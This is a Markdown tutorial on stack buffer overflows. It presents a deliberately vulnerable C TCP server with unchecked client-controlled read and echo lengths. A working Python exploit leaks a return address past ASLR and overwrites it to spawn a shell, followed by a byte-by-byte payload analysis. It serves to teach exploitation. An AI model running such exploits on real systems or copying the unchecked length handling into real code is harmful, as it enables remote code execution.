# Buff Overflow

<!-- @import "[TOC]" {cmd="toc" depthFrom=1 depthTo=6 orderedList=false} -->

<!-- code_chunk_output -->

- [Buff Overflow](#buff-overflow)
    - [Demo](#demo)
      - [1.run server](#1run-server)
        - [(1) server code: `server.c`](#1-server-code-serverc)
        - [(2) compile and run server](#2-compile-and-run-server)
      - [2.Attacker Side](#2attacker-side)
        - [(1) analyze the code](#1-analyze-the-code)
        - [(2) attack](#2-attack)
      - [3.Analyze How](#3analyze-how)
        - [(1) what client send](#1-what-client-send)
        - [(2) What the server actually receives](#2-what-the-server-actually-receives)
        - [(3) Why exactly 88](#3-why-exactly-88)

<!-- /code_chunk_output -->


### Demo

#### 1.run server

##### (1) server code: `server.c`
```c
// server.c  — forking TCP server on :9000
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <arpa/inet.h>
#include <sys/socket.h>

void give_shell() {                       // already in the binary; never called normally
    printf(">>> attacker-chosen code is running on the server!\n");
    fflush(stdout);
    system("/bin/sh");                    // shell appears on the SERVER's terminal
}

static int rd(int fd, void *p, int n){ int t=0,r; while(t<n){r=read(fd,(char*)p+t,n-t); if(r<=0)break; t+=r;} return t; }

void handle_client(int fd) {
    char buf[64];
    unsigned char hdr[4];
    if (rd(fd, hdr, 4) != 4) return;
    int wlen = (hdr[0]<<8)|hdr[1];        // client controls how much to WRITE in
    int elen = (hdr[2]<<8)|hdr[3];        // client controls how much to ECHO back
    rd(fd, buf, wlen);                    // BUG → OVER-WRITE  (overflow / RCE)
    write(fd, buf, elen);                 // BUG → OVER-READ   (leak adjacent stack)
}

int main() {
    signal(SIGCHLD, SIG_IGN);
    int s = socket(AF_INET, SOCK_STREAM, 0), one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in a = {0};
    a.sin_family = AF_INET; a.sin_addr.s_addr = INADDR_ANY; a.sin_port = htons(9000);
    bind(s, (void*)&a, sizeof a); listen(s, 16);
    printf("listening on :9000 (pid %d)\n", getpid()); fflush(stdout);
    for (;;) {
        int c = accept(s, 0, 0);
        if (c < 0) continue;
        if (fork() == 0) { close(s); handle_client(c); close(c); _exit(0); }
        close(c);                          // one parent, a child per connection
    }
}
```

##### (2) compile and run server
```shell
gcc -g -O0 -fno-stack-protector -o server server.c
./server      # leave running in terminal A
```

#### 2.Attacker Side

##### (1) analyze the code

PIE randomizes the base, but offsets inside the binary never change. The attacker reads this once off their own copy

```shell
python3 - <<'EOF'
import subprocess, re
d = subprocess.check_output(["objdump","-d","server"]).decode()
G = int(re.search(r'([0-9a-f]+) <give_shell>:', d).group(1), 16)     # give_shell
R = int(re.search(r'call.*<handle_client>\n\s*([0-9a-f]+):', d).group(1), 16)  # return site in main
print("DELTA =", hex(G - R))
EOF
```

##### (2) attack

* set `DELTA`

```python
# exploit.py  — runs on the attacker's machine, talks only over the socket
import socket, struct, sys

HOST, PORT = "127.0.0.1", 9000
DELTA = 0x0        # <-- paste the DELTA you computed above

# Turns an address like 0x555555555179 into the 8 raw bytes \x79\x51\x55\x55\x55\x55\x00\x00
# < = little-endian (low byte first, how x86 stores addresses), Q = 8-byte unsigned.
def p64(x): return struct.pack("<Q", x)

def request(wlen, elen, data=b""):
    s = socket.socket(); s.connect((HOST, PORT))
    s.send(bytes([wlen>>8, wlen&0xff, elen>>8, elen&0xff]))
    if data: s.send(data)
    s.settimeout(0.5); out = b""
    try:
        while True:
            c = s.recv(4096)
            if not c: break
            out += c
    except socket.timeout: pass
    s.close(); return out

# ---------- STAGE 1: LEAK (defeat ASLR) ----------
# write exactly 64 bytes (fills buf, corrupts nothing), echo 256 (reads past buf)
leak = request(64, 256, b"A"*64)
tail = leak[64:]                      # everything after our 64 known bytes = live stack
leaked_ret = off = None
for i in range(0, len(tail)-8):
    v = struct.unpack("<Q", tail[i:i+8])[0]
    if 0x550000000000 <= v < 0x580000000000:   # looks like a PIE code pointer
        leaked_ret, off = v, 64 + i; break
if leaked_ret is None:
    print("no code pointer in leak:", leak.hex()); sys.exit(1)
print(f"[+] leaked return address = {hex(leaked_ret)} (at buffer offset {off})")

give_shell = leaked_ret + DELTA       # same binary → add the fixed DELTA
print(f"[+] computed give_shell    = {hex(give_shell)}")

# ---------- STAGE 2: EXPLOIT (same layout, thanks to fork) ----------
payload = b"A"*off + p64(give_shell)  # fill up to the return slot, then redirect
request(len(payload), 0, payload)
print("[+] overflow sent — watch terminal A (the server)")
```

```shell
python3 exploit.py
```

#### 3.Analyze How

##### (1) what client send
```python
payload = b"A"*off + p64(give_shell)      # off = 88
request(len(payload), 0, payload)
```

* The literal payload
```
byte index:  0        ...            87  88 89 90 91 92 93 94 95
content:     41 41 41 ...            41  79 51 55 55 55 55 00 00
             └──── 88 × 0x41 ("A") ───┘  └─ give_shell address ─┘
```

##### (2) What the server actually receives
```
header (4 bytes):  00 60 00 00
                   └─wlen=96─┘└─elen=0─┘      (0x0060 = 96)

then the 96 payload bytes above.
```

* Where each byte lands on the stack

```
offset in buf │ payload bytes            │ what's really there
──────────────┼──────────────────────────┼─────────────────────
   0  ..  63   │ 41 41 ... 41  (64 × A)   │ buf[0..63]        ← legit
  64  ..  71   │ 41 ... 41     ( 8 × A)   │ padding           ← clobbered, harmless
  72  ..  79   │ 41 ... 41     ( 8 × A)   │ saved rbp         ← clobbered, harmless
  80  ..  87   │ 41 ... 41     ( 8 × A)   │ (lower part)      ← clobbered
  88  ..  95   │ 79 51 55 55 55 55 00 00  │ RETURN ADDRESS    ← 💥 overwritten
```

##### (3) Why exactly 88

* the leak told us the return address sits `88 bytes` from the start of buf
* The next 8 bytes overwrite the 8-byte return address slot.